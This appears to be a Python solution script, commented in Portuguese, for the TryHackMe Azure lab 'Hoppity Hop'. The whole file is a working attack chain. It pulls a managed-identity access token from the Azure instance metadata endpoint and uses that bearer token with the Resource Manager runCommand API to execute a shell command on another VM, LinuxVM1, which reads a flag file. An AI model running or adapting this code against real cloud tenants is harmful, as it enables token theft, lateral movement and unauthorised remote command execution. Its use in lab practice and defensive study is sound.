#!/usr/bin/env python3
"""Lê a prova da segunda VM na sala Azure: Hoppity Hop.

Execute somente dentro da LinuxVM inicial do laboratório TryHackMe.
O script não altera usuários, senhas ou funções IAM.
"""

import json
import time
import urllib.parse
import urllib.request


IMDS = "http://169.254.169.254/metadata"
ARM = "https://management.azure.com"


def request_json(url, headers=None, *, method="GET", body=None):
    data = json.dumps(body).encode() if body is not None else None
    request = urllib.request.Request(url, headers=headers or {}, method=method, data=data)
    with urllib.request.urlopen(request, timeout=30) as response:
        payload = response.read()
        result = json.loads(payload) if payload else {}
        return response.headers, result


def main():
    _, metadata = request_json(
        f"{IMDS}/instance?api-version=2021-02-01", {"Metadata": "true"}
    )
    compute = metadata["compute"]
    subscription = compute["subscriptionId"]
    group = compute["resourceGroupName"]
    query = urllib.parse.urlencode(
        {"api-version": "2018-02-01", "resource": f"{ARM}/"}
    )
    _, identity = request_json(
        f"{IMDS}/identity/oauth2/token?{query}", {"Metadata": "true"}
    )
    headers = {
        "Authorization": f"Bearer {identity['access_token']}",
        "Content-Type": "application/json",
    }
    vm = (
        f"{ARM}/subscriptions/{subscription}/resourceGroups/{group}"
        "/providers/Microsoft.Compute/virtualMachines/LinuxVM1"
    )
    _, resource = request_json(f"{vm}?api-version=2024-07-01", headers)
    print(f"VM de destino encontrada: {resource['name']}")

    operation_headers, _ = request_json(
        f"{vm}/runCommand?api-version=2024-07-01",
        headers,
        method="POST",
        body={
            "commandId": "RunShellScript",
            "script": ["cat /home/tyler/flag.txt"],
        },
    )
    status_url = operation_headers.get("Azure-AsyncOperation")
    result_url = operation_headers.get("Location")
    if not status_url or not result_url:
        raise RuntimeError("A API não retornou os endereços de acompanhamento.")

    for attempt in range(1, 31):
        _, status = request_json(status_url, headers)
        state = status.get("status", "desconhecido")
        print(f"Execução remota: {state} ({attempt}/30)")
        if state == "Succeeded":
            break
        if state in {"Failed", "Canceled"}:
            raise RuntimeError(f"A execução remota terminou com estado {state}.")
        time.sleep(5)
    else:
        raise TimeoutError("A execução não terminou em 150 segundos.")

    _, result = request_json(result_url, headers)
    for entry in result.get("value", []):
        if entry.get("message"):
            print(entry["message"].strip())


if __name__ == "__main__":
    main()
